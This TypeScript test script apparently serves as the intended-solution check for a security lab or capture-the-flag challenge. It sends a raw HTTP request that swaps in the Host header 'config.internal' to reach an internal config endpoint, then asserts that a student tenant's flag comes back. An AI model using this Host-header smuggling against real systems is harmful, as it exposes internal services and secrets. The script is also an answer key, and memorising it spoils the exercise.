import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, request: string) => ({
  text: String((await c.post('/api/raw', { request })).json().response),
});

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await send(
    c,
    'GET http://www.northwind.example/config HTTP/1.1\nHost: config.internal\n\n',
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
